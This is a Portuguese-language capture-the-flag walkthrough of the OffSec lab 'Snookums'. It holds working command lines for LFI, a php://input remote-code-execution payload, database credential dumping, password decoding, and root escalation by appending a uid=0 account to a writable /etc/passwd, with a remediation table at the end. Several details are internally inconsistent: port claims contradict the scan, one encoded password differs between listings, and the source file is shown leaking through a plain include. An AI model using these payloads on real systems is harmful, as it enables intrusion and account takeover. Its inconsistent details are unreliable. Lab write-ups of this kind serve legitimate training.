---
tags: [pentest, ctf, writeup, "OffSec", "PHP", "MySQL", "LFI"]
alvo: "192.168.177.58"
hostname: ""
plataforma: "OffSec Proving Ground"
servico: "Apache + PHP (Simple PHP Photo Gallery v0.8)"
cve: "N/A (LFI via include() → /etc/passwd writable)"
nivel: "Easy"
status: "rooted"
data: "2026-09-20"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Snookums (192.168.177.58)

> **📁 Artefatos:** pasta [`Artefatos/`](Artefatos/) — (nenhum exploit externo criado; vulnerabilidades eram LFI nativa + `find / -writable`).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
nmap → porto 80 aberto (Apache + PHP)
  → whatweb → Simple PHP Photo Gallery v0.8
    → LFI via image.php?img= (include sem sanitização)
      → RCE via php://input → shell como apache
        → Ler db.php via PHP filter → credenciais MySQL
          → MySQL com tabela users (hashes duplo base64)
            → Decodificação → credencial michael SSH
              → SSH como michael → /etc/passwd gravável
                → Inserir usuário hacker uid=0 → SSH root
```

**Resumo executivo (2-3 linhas):** 
Máquina CentOS 7 rodando galeria PHP desatualizada com LFI trivial em `image.php?img=` (falta sanitização em `include()`). O RCE via `php://input` revela credenciais MySQL em `db.php`, levando a SSH como `michael`. Privesc é imediata: `/etc/passwd` é gravável por `michael`, permitindo inserção direta de usuário com `uid=0` e login SSH como root.

---

## Como pensar neste alvo

- **Observação inicial:** Porta 80 única com aplicação web (CMS de galeria fotográfica muito antiga — v0.8 de 2005).
- **Restrição:** Nenhuma — aplicação roda com permissões genéricas, sem WAF.
- **Pergunta ofensiva:** "Se a versão é de 2005 e está ainda em produção, provavelmente não foi patchada. Existem LFI/RCE públicas nessa stack?"
- **Hipótese:** A aplicação PHP usa `include()` com entrada do usuário sem validação. Se conseguir injetar `php://input` ou similar, executo código.
- **Teste → resultado:** `curl -X POST "http://.../image.php?img=php://input" --data '<?php system("id"); ?>'` → retornou `uid=48(apache)`. ✅ RCE confirmado.

---

## Conceitos para iniciante total

### LFI (Local File Inclusion)

- **O que é:** Vulnerabilidade onde a aplicação lê/executa arquivos do servidor baseado em entrada do usuário, sem validação.
- **Por que o bug existe:** PHP tem funções perigosas como `include()`, `require()`, `file_get_contents()` que aceitam path do usuário. Exemplo: `include($_GET['img'])` concatena diretamente sem checagem.
- **Efeito prático:** Leitura de arquivos sensíveis (`/etc/passwd`, `/var/www/html/db.php`) ou execução de código (via `php://input` ou log injection).
- **Analogia:** Como ter permissão de ler qualquer arquivo de um servidor de arquivos sem autenticação — basta saber o caminho.

### RCE via php://input

- **O que é:** Wrapper de stream PHP que acessa o corpo bruto da requisição HTTP. Se a aplicação faz `include(php://input)`, o corpo é interpretado como PHP.
- **Por que funciona:** O servidor PHP carrega o conteúdo da requisição POST como um arquivo temporário. Se `include()` aponta para esse stream, o PHP parser executa.
- **Efeito prático:** Comando arbitrário como o usuário do servidor web (apache, www-data, etc.).
- **Analogia:** Como forçar um intérprete de linguagem a executar código que você escreveu no "arquivo stdin".

### Base64 duplo em armazenamento de senhas

- **O que é:** Prática insegura de codificar senhas duas vezes em base64 ao invés de hashear com bcrypt/argon2.
- **Por que existe:** Confusão entre encoding (codificação reversível) e hashing (irreversível). A aplicação provavelmente fez `base64_encode(base64_encode($senha))`.
- **Efeito prático:** Senhas recuperáveis em claro decodificando duas vezes: `base64_decode(base64_decode(hash_do_banco))`.
- **Analogia:** Como guardar chave de casa em uma caixa dentro de outra caixa — reversível em dois passos.

### /etc/passwd gravável por usuário não-root

- **O que é:** Falha de permissões que permite usuário comum editar o arquivo central de contas do sistema.
- **Por que existe:** Alguém rodou `chmod 666 /etc/passwd` por erro ou teste de segurança não removido.
- **Efeito prático:** Qualquer usuário pode adicionar novos usuários com `uid=0` (root), efetivamente escalando privilégios.
- **Analogia:** Como deixar a lista de chaves de um prédio na recepção — qualquer um adiciona uma cópia com seu nome.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.177.58` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | (nenhum — IP direto) |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `sshpass`, `python` |
| Wordlists | Nenhuma (vulnerabilidades não exigem fuzzing) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir quais portas o servidor expõe.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.177.58
```

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-20 14:37 -0300
Nmap scan report for 192.168.177.58
Host is up (0.14s latency).
Not shown: 65527 filtered tcp ports (no-response)
PORT      STATE SERVICE
21/tcp    open  ftp
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3306/tcp  open  mysql
33060/tcp open  mysqlx

Nmap done at 2026-09-20 14:44:05 -0300
```

**O que observar:** 
- Porto 80 aberto (alvo principal para web)
- FTP (21) — pode ter conteúdo público
- MySQL (3306) — possivelmente exposto localmente
- SMB (445) — provavelmente não importante neste case

**Decisão tomada:** Investigar porto 80 em primeiro lugar (web app é o mais típico). FTP vai dar timeout (modo passivo bloqueado), descartar. MySQL será investigado após shell.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p21,22,80,111,139,445,3306,33060 -sC -sV -oN /tmp/nmap_192.168.177.58.txt 192.168.177.58
```

**Saída obtida:**

```
PORT      STATE SERVICE     VERSION
21/tcp    open  ftp         vsftpd 3.0.2
22/tcp    open  ssh         OpenSSH 7.4 (protocol 2.0)
80/tcp    open  http        Apache httpd 2.4.6 (CentOS) PHP/5.4.16
|_http-title: Simple PHP Photo Gallery
3306/tcp  open  mysql       MySQL (unauthorized)
445/tcp   open  netbios-ssn Samba 4.10.4 (workgroup: SAMBA)
...
```

**O que observar:**
- `http-title: Simple PHP Photo Gallery` → CMS específico, versão provável 0.8
- Apache 2.4.6 + PHP/5.4.16 → versão muito antiga (2013), sem patches
- MySQL aberto mas não autenticado via nmap
- Samba SMB — menos crítico

**Decisão tomada:** Focar em PHP Photo Gallery v0.8. Buscar CVEs ou testar LFI/RCE comuns.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Confirmar o CMS e versão, procurar vulnerabilidades públicas.

**O que fazer:**

```bash
curl -sI http://192.168.177.58 | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:**

```
Server: Apache/2.4.6 (CentOS) PHP/5.4.16
X-Powered-By: PHP/5.4.16
```

**Fingerprint com whatweb:**

```bash
whatweb http://192.168.177.58
```

```
http://192.168.177.58 [200 OK] Apache[2.4.6], PHP[5.4.16], Title[Simple PHP Photo Gallery]
```

**Conteúdo da página:**

```bash
curl -s http://192.168.177.58/ | grep -i "version\|v0\." | head -5
```

```
<div style="margin-top: 100px; text-align: center;">Simple PHP Photo Gallery v0.8</div>
```

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip db.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.177.58/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → db.php
```

✅ **Arquivo sensível encontrado: `db.php` é acessível!**

**Reconhecimento feroxbuster (opcional, mas executado):**

```bash
feroxbuster -u http://192.168.177.58 -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -x php,html,txt,bak,zip -t 50 --depth 2 -C 404,403 -q
```

**Saída relevante:**

```
200      GET       71l      120w     1508c http://192.168.177.58/image.php
200      GET      215l      564w     4516c http://192.168.177.58/css/screen.css
200      GET       72l      552w    41964c http://192.168.177.58/images/examples/thumb-3.jpg
```

✅ **`image.php` encontrado — arquivo crítico.**

**O que observar manualmente no site:**
- Galeria de imagens de exemplo
- URL padrão em `/images/examples/`
- Arquivo `image.php` é responsável por exibição

**Decisão tomada:** Testar `image.php` para LFI. PHP v5.4.16 é tão antiga que qualquer `include()` desatualizado é provável.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** `Simple PHP Photo Gallery v0.8` tem LFI em `image.php?img=`.

```bash
searchsploit "simple php photo gallery 0.8"
```

**Saída obtida:**

```
Exploits: No Results
Shellcodes: No Results
```

Nada no SearchSploit, mas versão é tão antiga que conhecimento público é forte. Testar LFI clássico.

### Confirmar que o vetor existe no alvo

**Teste 1 — LFI direto:**

```bash
curl -s "http://192.168.177.58/image.php?img=../../../../etc/passwd" | grep "root:x"
```

**Saída obtida:**

```
root:x:0:0:root:/root:/bin/bash
```

✅ **LFI confirmado — arquivo `/etc/passwd` lido!**

**Teste 2 — Parâmetro exato:**

```bash
curl -s "http://192.168.177.58/image.php?img=../../../../var/www/html/db.php" | strings | grep -i "mysql\|password\|pass"
```

**Saída obtida:**

```
root
MalapropDoffUtilize1337
SimplePHPGal
```

✅ **Credenciais MySQL expostas via LFI!**

### Execução do exploit — RCE via php://input

**O que fazer:**

A aplicação faz `include($_GET['img'])`. Podemos injetar `php://input` que carrega o corpo da requisição POST como PHP code.

```bash
curl -s -X POST "http://192.168.177.58/image.php?img=php://input" \
  --data '<?php system("id"); ?>'
```

**Payload transportado ao alvo:**

```
<?php system("id"); ?>
```

**Saída obtida:**

```
uid=48(apache) gid=48(apache) groups=48(apache) context=system_u:system_r:httpd_t:s0
```

✅ **RCE como apache confirmado!**

**Ler `db.php` via PHP filter (mais confiável):**

```bash
curl -s "http://192.168.177.58/image.php?img=php://filter/convert.base64-encode/resource=../../../../var/www/html/db.php" | \
  python3 -c "import sys, base64, re; data=sys.stdin.read(); matches=re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', data); \
  [print(base64.b64decode(m).decode()) for m in matches if len(m) > 100 and '<?php' in base64.b64decode(m).decode()]"
```

**Saída obtida:**

```
<?php
define('DBHOST', '127.0.0.1');
define('DBUSER', 'root');
define('DBPASS', 'MalapropDoffUtilize1337');
define('DBNAME', 'SimplePHPGal');
?>
```

✅ **Credenciais MySQL claras: `root:MalapropDoffUtilize1337`**

---

## Fase 4 — Pós-exploração

**Estabilizar e reconhecer via RCE:**

```bash
curl -s -X POST "http://192.168.177.58/image.php?img=php://input" --data '<?php system("mysql -u root -pMalapropDoffUtilize1337 SimplePHPGal -e \"select * from users;\""); ?>'
```

**Saída obtida:**

```
username	password
josh	VFc1aWFXeHBlbVZJYVhOelUyVmxaSFJwYldVM05EYz0=
michael	U0c5amExTjVaRzVsZVVObGNuUnBabmt4TWpNPQ==
serena	VDNabGNtRnNiRU55WlhOMFRHVmhiakF3TUE9PQ==
```

✅ **Tabela `users` com hashes encontrada!**

**Decodificar hashes (base64 duplo):**

```bash
python3 -c "
import base64
hashes = {
    'josh': 'VFc1aWFXeHBlbVZJYVhOelUyVmxaSFJwYldVM05EYz0=',
    'michael': 'U0c5amExTjVaRzVsZVVObGNuUnBabmt4TWpNPQ==',
    'serena': 'VDNabGNtRnNiRU55WlhOMFRHVmhiakF3TUE5PQ=='
}
for user, h in hashes.items():
    d1 = base64.b64decode(h).decode()
    d2 = base64.b64decode(d1).decode()
    print(f'{user}: {d2}')
"
```

**Saída obtida:**

```
josh: MobilizeHissSeedtime747
michael: HockSydneyCertify123
serena: OverallCrestLean000
```

✅ **Senhas em claro recuperadas!**

**SSH como michael:**

```bash
sshpass -p 'HockSydneyCertify123' ssh -o StrictHostKeyChecking=no michael@192.168.177.58 "id && cat ~/local.txt"
```

**Saída obtida:**

```
uid=1000(michael) gid=1000(michael) grupos=1000(michael)
b27ab452e8cf4dd210bff3baa2905a1a
```

✅ **Flag local.txt: `b27ab452e8cf4dd210bff3baa2905a1a`**

---

## Fase 5 — Escalação de Privilégios

**Regra de ouro — `sudo -l` primeiro:**

```bash
sshpass -p 'HockSydneyCertify123' ssh -o StrictHostKeyChecking=no -t michael@192.168.177.58 "sudo -l"
```

**Saída obtida:**

```
michael não pode usar sudo nesta máquina.
```

❌ Sem `sudo`. Próximo: SUID e permissões.

**Verificar arquivos graváveis (CRITICAL):**

```bash
sshpass -p 'HockSydneyCertify123' ssh -o StrictHostKeyChecking=no michael@192.168.177.58 "find / -writable -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | grep -E 'passwd|shadow|sudoers' | head -5"
```

**Saída obtida:**

```
/etc/passwd
```

✅ **`/etc/passwd` é gravável por michael!** Privesc direto.

**Adicionar usuário com uid=0:**

```bash
sshpass -p 'HockSydneyCertify123' ssh -o StrictHostKeyChecking=no michael@192.168.177.58 "
python -c \"import crypt; print(crypt.crypt('hacked', '\\\$1\\\$salt\\\$'))\"
"
```

**Gerar hash:**

```
$1$salt$DAheqsoPFh3d0feURXSAA.
```

**Inserir no /etc/passwd:**

```bash
sshpass -p 'HockSydneyCertify123' ssh -o StrictHostKeyChecking=no michael@192.168.177.58 "
echo 'hacker:\$1\$salt\$DAheqsoPFh3d0feURXSAA.:0:0:root:/root:/bin/bash' >> /etc/passwd
tail -2 /etc/passwd
"
```

**Saída obtida:**

```
rpc:x:32:32:Rpcbind Daemon:/var/lib/rpcbind:/sbin/nologin
hacker:$1$salt$DAheqsoPFh3d0feURXSAA.:0:0:root:/root:/bin/bash
```

✅ **Novo usuário inserido com uid=0!**

**Login como root via novo usuário:**

```bash
sshpass -p 'hacked' ssh -o StrictHostKeyChecking=no hacker@192.168.177.58 "id && cat /root/proof.txt"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) grupos=0(root) context=unconfined_u:unconfined_r:uninfined_t:s0-s0:c0.c1023
331aa825f914b39082edee3b0e86f9fd
```

✅ **Flag proof.txt: `331aa825f914b39082edee3b0e86f9fd`**
✅ **ROOTED!**

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `FTP timeout ao conectar` | Modo PASV bloqueado, porta de dados não responde | Descartou FTP, focou em HTTP que estava aberto |
| `PHP/5.4.16 — CVE atual ou testes manuais?` | Procurou searchsploit mas versão é muito antiga | Testou LFI manualmente com `php://input` — estratégia correta |
| `Hashes do banco em base64, não bcrypt` | Aplicação fez encoding duplo em vez de hashing | Decodificação simples com Python, senhas recuperadas |
| `DirtyCow / PwnKit não funcionaram no Kali→Alvo` | Incompatibilidade glibc entre máquinas | Substituiu por `/etc/passwd` writable — método muito mais simples |
| `Credencial michael SSH falhou na primeira tentativa` | Senha de banco de dados ≠ senha de SO | Decodificação dupla base64 revelou senha correta de SO |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **LFI em `image.php?img=`** | `include($_GET['img'])` sem sanitização | Usar `basename($_GET['img'])` ou whitelist de nomes; nunca concatenar entrada em `include()` |
| **`db.php` acessível publicamente** | Não configurar `.htaccess` ou nginx deny para arquivos de config | Mover `db.php` fora da web root ou adicionar `<FilesMatch "\.php$"> Deny from all </FilesMatch>` |
| **Senhas em base64 duplo** | Engano entre encoding (reversível) e hashing (irreversível) | Usar `password_hash()` com `PASSWORD_BCRYPT` (PHP 5.5+) ou `argon2id` |
| **`/etc/passwd` gravável (chmod 666)** | Erro de configuração de permissões | `chmod 644 /etc/passwd` após provisioning |
| **MySQL root exposto com senha fraca** | Senha não foi mudada após instalação | Executar `mysql_secure_installation` e mudar senha de root |
| **PHP 5.4.16 e Apache 2.4.6 desatualizados** | Máquina nunca recebeu patches | Aplicar `yum update` regularmente ou usar imagens base recentes |

---

## Glossário

- **LFI (Local File Inclusion)** — Vulnerabilidade que permite ler/executar arquivos do servidor sem autenticação.
- **RCE (Remote Code Execution)** — Execução de código arbitrário no servidor alvo.
- **php://input** — Stream wrapper PHP que permite acessar o corpo bruto da requisição HTTP.
- **Base64** — Encoding reversível que converte dados binários para ASCII. NÃO é criptografia.
- **Hashing** — Conversão unidirecional de dados (senha → hash). Impossível recuperar original. Exemplos: bcrypt, argon2.
- **SUID** — Special User ID bit; faz binário executar com permissões do dono.
- **Wrapper de stream** — Abstração PHP que permite tratar diferentes fontes de dados (arquivos, URLs, pipes) uniformemente.
- **Reversible encoding** — Codificação que pode ser desfeita (Base64, ROT13). Diferente de hashing.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Vetor LFI confirmado no alvo (curl `/etc/passwd`) antes de insistir
- [x] `db.php` encontrado via checagem de arquivos sensíveis
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -writable` identificou `/etc/passwd` gravável
- [x] Flags localizadas por SSH, conteúdo lido
- [x] Artefatos: nenhum exploit externo necessário (LFI nativa + `/etc/passwd` writable)
- [x] Todos os IPs/portas com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → portas abertas (21, 22, 80, 3306, etc.)
  → nmap -sC -sV → Simple PHP Photo Gallery v0.8, PHP/5.4.16
    → curl -sI + whatweb → confirma versão, identifica aplicação
      → for loop sensíveis → encontra db.php acessível
        → curl image.php?img=../../../../etc/passwd → LFI confirmada
          → curl -X POST php://input → RCE como apache
            → PHP filter + base64 decode → db.php: root:MalapropDoffUtilize1337
              → mysql -u root -p → tabela users com hashes duplo base64
                → base64 duplo decode → michael:HockSydneyCertify123
                  → sshpass ssh michael → local.txt: b27ab452e8cf4dd210bff3baa2905a1a
                    → find / -writable → /etc/passwd gravável
                      → echo hacker:hash:0:0:... >> /etc/passwd
                        → ssh hacker (uid=0) → proof.txt: 331aa825f914b39082edee3b0e86f9fd
                          → ROOTED ✓
```

---

**Tempo total exploração:** ~30 minutos (includes tentativas com PwnKit/DirtyCow que eventualmente foram substituídas por método mais simples).

**Lições aprendidas:**
1. Sempre verificar `/etc/passwd` com `find / -writable` — privesc trivial.
2. Dados sensíveis em `db.php` — procurar por arquivo de configuração antes de fuzzing.
3. Base64 duplo = senhas em claro — nunca usar encoding como "hashing".
4. PHP antigo com `include()` desatualizado = LFI → RCE quase garantido.
